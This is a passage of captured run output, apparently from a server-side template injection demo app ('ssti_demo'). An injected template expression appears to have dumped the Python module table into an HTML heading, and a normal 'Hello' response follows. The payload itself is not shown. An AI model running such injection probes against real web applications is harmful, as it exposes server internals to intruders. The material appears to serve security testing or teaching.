 'logging.config': <module 'logging.config' from '/usr/local/lib/python3.9/logging/config.py'>,
 'logging.handlers': <module 'logging.handlers' from '/usr/local/lib/python3.9/logging/handlers.py'>,
 'lzma': <module 'lzma' from '/usr/local/lib/python3.9/lzma.py'>,
 'marshal': <module 'marshal' (built-in)>,
 'math': <module 'math' from '/usr/local/lib/python3.9/lib-dynload/math.cpython-39-x86_64-linux-gnu.so'>,
 'mimetypes': <module 'mimetypes' from '/usr/local/lib/python3.9/mimetypes.py'>,
 'more_itertools': <module 'more_itertools' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/more_itertools/__init__.py'>,
 'more_itertools.more': <module 'more_itertools.more' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/more_itertools/more.py'>,
 'more_itertools.recipes': <module 'more_itertools.recipes' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/more_itertools/recipes.py'>,
 'ntpath': <module 'ntpath' from '/usr/local/lib/python3.9/ntpath.py'>,
 'numbers': <module 'numbers' from '/usr/local/lib/python3.9/numbers.py'>,
 'opcode': <module 'opcode' from '/usr/local/lib/python3.9/opcode.py'>,
 'operator': <module 'operator' from '/usr/local/lib/python3.9/operator.py'>,
 'os': <module 'os' from '/usr/local/lib/python3.9/os.py'>,
 'os.path': <module 'posixpath' from '/usr/local/lib/python3.9/posixpath.py'>,
 'packaging': <module 'packaging' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/__init__.py'>,
 'packaging._elffile': <module 'packaging._elffile' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/_elffile.py'>,
 'packaging._manylinux': <module 'packaging._manylinux' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/_manylinux.py'>,
 'packaging._musllinux': <module 'packaging._musllinux' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/_musllinux.py'>,
 'packaging._parser': <module 'packaging._parser' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/_parser.py'>,
 'packaging._structures': <module 'packaging._structures' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/_structures.py'>,
 'packaging._tokenizer': <module 'packaging._tokenizer' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/_tokenizer.py'>,
 'packaging.licenses': <module 'packaging.licenses' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/licenses/__init__.py'>,
 'packaging.licenses._spdx': <module 'packaging.licenses._spdx' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/licenses/_spdx.py'>,
 'packaging.markers': <module 'packaging.markers' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/markers.py'>,
 'packaging.requirements': <module 'packaging.requirements' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/requirements.py'>,
 'packaging.specifiers': <module 'packaging.specifiers' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/specifiers.py'>,
 'packaging.tags': <module 'packaging.tags' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/tags.py'>,
 'packaging.utils': <module 'packaging.utils' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/utils.py'>,
 'packaging.version': <module 'packaging.version' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/packaging/version.py'>,
 'pathlib': <module 'pathlib' from '/usr/local/lib/python3.9/pathlib.py'>,
 'pickle': <module 'pickle' from '/usr/local/lib/python3.9/pickle.py'>,
 'pkgutil': <module 'pkgutil' from '/usr/local/lib/python3.9/pkgutil.py'>,
 'platform': <module 'platform' from '/usr/local/lib/python3.9/platform.py'>,
 'posix': <module 'posix' (built-in)>,
 'posixpath': <module 'posixpath' from '/usr/local/lib/python3.9/posixpath.py'>,
 'pprint': <module 'pprint' from '/usr/local/lib/python3.9/pprint.py'>,
 'pwd': <module 'pwd' (built-in)>,
 'pytz': <module 'pytz' from '/usr/local/lib/python3.9/site-packages/pytz/__init__.py'>,
 'pytz.exceptions': <module 'pytz.exceptions' from '/usr/local/lib/python3.9/site-packages/pytz/exceptions.py'>,
 'pytz.lazy': <module 'pytz.lazy' from '/usr/local/lib/python3.9/site-packages/pytz/lazy.py'>,
 'pytz.tzfile': <module 'pytz.tzfile' from '/usr/local/lib/python3.9/site-packages/pytz/tzfile.py'>,
 'pytz.tzinfo': <module 'pytz.tzinfo' from '/usr/local/lib/python3.9/site-packages/pytz/tzinfo.py'>,
 'queue': <module 'queue' from '/usr/local/lib/python3.9/queue.py'>,
 'quopri': <module 'quopri' from '/usr/local/lib/python3.9/quopri.py'>,
 'random': <module 'random' from '/usr/local/lib/python3.9/random.py'>,
 're': <module 're' from '/usr/local/lib/python3.9/re.py'>,
 'reprlib': <module 'reprlib' from '/usr/local/lib/python3.9/reprlib.py'>,
 'secrets': <module 'secrets' from '/usr/local/lib/python3.9/secrets.py'>,
 'select': <module 'select' from '/usr/local/lib/python3.9/lib-dynload/select.cpython-39-x86_64-linux-gnu.so'>,
 'selectors': <module 'selectors' from '/usr/local/lib/python3.9/selectors.py'>,
 'setuptools': <module 'setuptools' from '/usr/local/lib/python3.9/site-packages/setuptools/__init__.py'>,
 'setuptools._core_metadata': <module 'setuptools._core_metadata' from '/usr/local/lib/python3.9/site-packages/setuptools/_core_metadata.py'>,
 'setuptools._distutils': <module 'distutils' (/usr/local/lib/python3.9/site-packages/setuptools/_distutils/__init__.py)>,
 'setuptools._entry_points': <module 'setuptools._entry_points' from '/usr/local/lib/python3.9/site-packages/setuptools/_entry_points.py'>,
 'setuptools._imp': <module 'setuptools._imp' from '/usr/local/lib/python3.9/site-packages/setuptools/_imp.py'>,
 'setuptools._importlib': <module 'setuptools._importlib' from '/usr/local/lib/python3.9/site-packages/setuptools/_importlib.py'>,
 'setuptools._itertools': <module 'setuptools._itertools' from '/usr/local/lib/python3.9/site-packages/setuptools/_itertools.py'>,
 'setuptools._normalization': <module 'setuptools._normalization' from '/usr/local/lib/python3.9/site-packages/setuptools/_normalization.py'>,
 'setuptools._path': <module 'setuptools._path' from '/usr/local/lib/python3.9/site-packages/setuptools/_path.py'>,
 'setuptools._reqs': <module 'setuptools._reqs' from '/usr/local/lib/python3.9/site-packages/setuptools/_reqs.py'>,
 'setuptools._static': <module 'setuptools._static' from '/usr/local/lib/python3.9/site-packages/setuptools/_static.py'>,
 'setuptools.command': <module 'setuptools.command' from '/usr/local/lib/python3.9/site-packages/setuptools/command/__init__.py'>,
 'setuptools.config': <module 'setuptools.config' from '/usr/local/lib/python3.9/site-packages/setuptools/config/__init__.py'>,
 'setuptools.config._apply_pyprojecttoml': <module 'setuptools.config._apply_pyprojecttoml' from '/usr/local/lib/python3.9/site-packages/setuptools/config/_apply_pyprojecttoml.py'>,
 'setuptools.config.expand': <module 'setuptools.config.expand' from '/usr/local/lib/python3.9/site-packages/setuptools/config/expand.py'>,
 'setuptools.config.pyprojecttoml': <module 'setuptools.config.pyprojecttoml' from '/usr/local/lib/python3.9/site-packages/setuptools/config/pyprojecttoml.py'>,
 'setuptools.config.setupcfg': <module 'setuptools.config.setupcfg' from '/usr/local/lib/python3.9/site-packages/setuptools/config/setupcfg.py'>,
 'setuptools.depends': <module 'setuptools.depends' from '/usr/local/lib/python3.9/site-packages/setuptools/depends.py'>,
 'setuptools.discovery': <module 'setuptools.discovery' from '/usr/local/lib/python3.9/site-packages/setuptools/discovery.py'>,
 'setuptools.dist': <module 'setuptools.dist' from '/usr/local/lib/python3.9/site-packages/setuptools/dist.py'>,
 'setuptools.errors': <module 'setuptools.errors' from '/usr/local/lib/python3.9/site-packages/setuptools/errors.py'>,
 'setuptools.extension': <module 'setuptools.extension' from '/usr/local/lib/python3.9/site-packages/setuptools/extension.py'>,
 'setuptools.logging': <module 'setuptools.logging' from '/usr/local/lib/python3.9/site-packages/setuptools/logging.py'>,
 'setuptools.monkey': <module 'setuptools.monkey' from '/usr/local/lib/python3.9/site-packages/setuptools/monkey.py'>,
 'setuptools.version': <module 'setuptools.version' from '/usr/local/lib/python3.9/site-packages/setuptools/version.py'>,
 'setuptools.warnings': <module 'setuptools.warnings' from '/usr/local/lib/python3.9/site-packages/setuptools/warnings.py'>,
 'shutil': <module 'shutil' from '/usr/local/lib/python3.9/shutil.py'>,
 'signal': <module 'signal' from '/usr/local/lib/python3.9/signal.py'>,
 'site': <module 'site' from '/usr/local/lib/python3.9/site.py'>,
 'socket': <module 'socket' from '/usr/local/lib/python3.9/socket.py'>,
 'socketserver': <module 'socketserver' from '/usr/local/lib/python3.9/socketserver.py'>,
 'sqlite3': <module 'sqlite3' from '/usr/local/lib/python3.9/sqlite3/__init__.py'>,
 'sqlite3.dbapi2': <module 'sqlite3.dbapi2' from '/usr/local/lib/python3.9/sqlite3/dbapi2.py'>,
 'sqlparse': <module 'sqlparse' from '/usr/local/lib/python3.9/site-packages/sqlparse/__init__.py'>,
 'sqlparse.cli': <module 'sqlparse.cli' from '/usr/local/lib/python3.9/site-packages/sqlparse/cli.py'>,
 'sqlparse.engine': <module 'sqlparse.engine' from '/usr/local/lib/python3.9/site-packages/sqlparse/engine/__init__.py'>,
 'sqlparse.engine.filter_stack': <module 'sqlparse.engine.filter_stack' from '/usr/local/lib/python3.9/site-packages/sqlparse/engine/filter_stack.py'>,
 'sqlparse.engine.grouping': <module 'sqlparse.engine.grouping' from '/usr/local/lib/python3.9/site-packages/sqlparse/engine/grouping.py'>,
 'sqlparse.engine.statement_splitter': <module 'sqlparse.engine.statement_splitter' from '/usr/local/lib/python3.9/site-packages/sqlparse/engine/statement_splitter.py'>,
 'sqlparse.exceptions': <module 'sqlparse.exceptions' from '/usr/local/lib/python3.9/site-packages/sqlparse/exceptions.py'>,
 'sqlparse.filters': <module 'sqlparse.filters' from '/usr/local/lib/python3.9/site-packages/sqlparse/filters/__init__.py'>,
 'sqlparse.filters.aligned_indent': <module 'sqlparse.filters.aligned_indent' from '/usr/local/lib/python3.9/site-packages/sqlparse/filters/aligned_indent.py'>,
 'sqlparse.filters.others': <module 'sqlparse.filters.others' from '/usr/local/lib/python3.9/site-packages/sqlparse/filters/others.py'>,
 'sqlparse.filters.output': <module 'sqlparse.filters.output' from '/usr/local/lib/python3.9/site-packages/sqlparse/filters/output.py'>,
 'sqlparse.filters.reindent': <module 'sqlparse.filters.reindent' from '/usr/local/lib/python3.9/site-packages/sqlparse/filters/reindent.py'>,
 'sqlparse.filters.right_margin': <module 'sqlparse.filters.right_margin' from '/usr/local/lib/python3.9/site-packages/sqlparse/filters/right_margin.py'>,
 'sqlparse.filters.tokens': <module 'sqlparse.filters.tokens' from '/usr/local/lib/python3.9/site-packages/sqlparse/filters/tokens.py'>,
 'sqlparse.formatter': <module 'sqlparse.formatter' from '/usr/local/lib/python3.9/site-packages/sqlparse/formatter.py'>,
 'sqlparse.keywords': <module 'sqlparse.keywords' from '/usr/local/lib/python3.9/site-packages/sqlparse/keywords.py'>,
 'sqlparse.lexer': <module 'sqlparse.lexer' from '/usr/local/lib/python3.9/site-packages/sqlparse/lexer.py'>,
 'sqlparse.sql': <module 'sqlparse.sql' from '/usr/local/lib/python3.9/site-packages/sqlparse/sql.py'>,
 'sqlparse.tokens': <module 'sqlparse.tokens' from '/usr/local/lib/python3.9/site-packages/sqlparse/tokens.py'>,
 'sqlparse.utils': <module 'sqlparse.utils' from '/usr/local/lib/python3.9/site-packages/sqlparse/utils.py'>,
 'sre_compile': <module 'sre_compile' from '/usr/local/lib/python3.9/sre_compile.py'>,
 'sre_constants': <module 'sre_constants' from '/usr/local/lib/python3.9/sre_constants.py'>,
 'sre_parse': <module 'sre_parse' from '/usr/local/lib/python3.9/sre_parse.py'>,
 'ssl': <module 'ssl' from '/usr/local/lib/python3.9/ssl.py'>,
 'ssti_demo': <module 'ssti_demo' from '/app/ssti_demo/__init__.py'>,
 'ssti_demo.settings': <module 'ssti_demo.settings' from '/app/ssti_demo/settings.py'>,
 'ssti_demo.urls': <module 'ssti_demo.urls' from '/app/ssti_demo/urls.py'>,
 'ssti_demo.views': <module 'ssti_demo.views' from '/app/ssti_demo/views.py'>,
 'ssti_demo.wsgi': <module 'ssti_demo.wsgi' from '/app/ssti_demo/wsgi.py'>,
 'stat': <module 'stat' from '/usr/local/lib/python3.9/stat.py'>,
 'statistics': <module 'statistics' from '/usr/local/lib/python3.9/statistics.py'>,
 'string': <module 'string' from '/usr/local/lib/python3.9/string.py'>,
 'stringprep': <module 'stringprep' from '/usr/local/lib/python3.9/stringprep.py'>,
 'struct': <module 'struct' from '/usr/local/lib/python3.9/struct.py'>,
 'subprocess': <module 'subprocess' from '/usr/local/lib/python3.9/subprocess.py'>,
 'sys': <module 'sys' (built-in)>,
 'sysconfig': <module 'sysconfig' from '/usr/local/lib/python3.9/sysconfig.py'>,
 'tempfile': <module 'tempfile' from '/usr/local/lib/python3.9/tempfile.py'>,
 'termios': <module 'termios' from '/usr/local/lib/python3.9/lib-dynload/termios.cpython-39-x86_64-linux-gnu.so'>,
 'textwrap': <module 'textwrap' from '/usr/local/lib/python3.9/textwrap.py'>,
 'threading': <module 'threading' from '/usr/local/lib/python3.9/threading.py'>,
 'time': <module 'time' (built-in)>,
 'token': <module 'token' from '/usr/local/lib/python3.9/token.py'>,
 'tokenize': <module 'tokenize' from '/usr/local/lib/python3.9/tokenize.py'>,
 'traceback': <module 'traceback' from '/usr/local/lib/python3.9/traceback.py'>,
 'types': <module 'types' from '/usr/local/lib/python3.9/types.py'>,
 'typing': <module 'typing' from '/usr/local/lib/python3.9/typing.py'>,
 'typing.io': <class 'typing.io'>,
 'typing.re': <class 'typing.re'>,
 'typing_extensions': <module 'typing_extensions' from '/usr/local/lib/python3.9/site-packages/typing_extensions.py'>,
 'unicodedata': <module 'unicodedata' from '/usr/local/lib/python3.9/lib-dynload/unicodedata.cpython-39-x86_64-linux-gnu.so'>,
 'unittest': <module 'unittest' from '/usr/local/lib/python3.9/unittest/__init__.py'>,
 'unittest.case': <module 'unittest.case' from '/usr/local/lib/python3.9/unittest/case.py'>,
 'unittest.loader': <module 'unittest.loader' from '/usr/local/lib/python3.9/unittest/loader.py'>,
 'unittest.main': <module 'unittest.main' from '/usr/local/lib/python3.9/unittest/main.py'>,
 'unittest.result': <module 'unittest.result' from '/usr/local/lib/python3.9/unittest/result.py'>,
 'unittest.runner': <module 'unittest.runner' from '/usr/local/lib/python3.9/unittest/runner.py'>,
 'unittest.signals': <module 'unittest.signals' from '/usr/local/lib/python3.9/unittest/signals.py'>,
 'unittest.suite': <module 'unittest.suite' from '/usr/local/lib/python3.9/unittest/suite.py'>,
 'unittest.util': <module 'unittest.util' from '/usr/local/lib/python3.9/unittest/util.py'>,
 'urllib': <module 'urllib' from '/usr/local/lib/python3.9/urllib/__init__.py'>,
 'urllib.error': <module 'urllib.error' from '/usr/local/lib/python3.9/urllib/error.py'>,
 'urllib.parse': <module 'urllib.parse' from '/usr/local/lib/python3.9/urllib/parse.py'>,
 'urllib.request': <module 'urllib.request' from '/usr/local/lib/python3.9/urllib/request.py'>,
 'urllib.response': <module 'urllib.response' from '/usr/local/lib/python3.9/urllib/response.py'>,
 'uu': <module 'uu' from '/usr/local/lib/python3.9/uu.py'>,
 'uuid': <module 'uuid' from '/usr/local/lib/python3.9/uuid.py'>,
 'warnings': <module 'warnings' from '/usr/local/lib/python3.9/warnings.py'>,
 'weakref': <module 'weakref' from '/usr/local/lib/python3.9/weakref.py'>,
 'wsgiref': <module 'wsgiref' from '/usr/local/lib/python3.9/wsgiref/__init__.py'>,
 'wsgiref.handlers': <module 'wsgiref.handlers' from '/usr/local/lib/python3.9/wsgiref/handlers.py'>,
 'wsgiref.headers': <module 'wsgiref.headers' from '/usr/local/lib/python3.9/wsgiref/headers.py'>,
 'wsgiref.simple_server': <module 'wsgiref.simple_server' from '/usr/local/lib/python3.9/wsgiref/simple_server.py'>,
 'wsgiref.util': <module 'wsgiref.util' from '/usr/local/lib/python3.9/wsgiref/util.py'>,
 'zipfile': <module 'zipfile' from '/usr/local/lib/python3.9/zipfile.py'>,
 'zipimport': <module 'zipimport' (frozen)>,
 'zipp': <module 'zipp' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/zipp/__init__.py'>,
 'zipp.compat': <module 'zipp.compat' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/zipp/compat/__init__.py'>,
 'zipp.compat.py310': <module 'zipp.compat.py310' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/zipp/compat/py310.py'>,
 'zipp.glob': <module 'zipp.glob' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/zipp/glob.py'>,
 'zlib': <module 'zlib' from '/usr/local/lib/python3.9/lib-dynload/zlib.cpython-39-x86_64-linux-gnu.so'>}</h1></body></html>---
<html><body><h1>Hello, </h1></body></html>
[info] Execution completed in 0s
``````````

## STDERR

(empty)
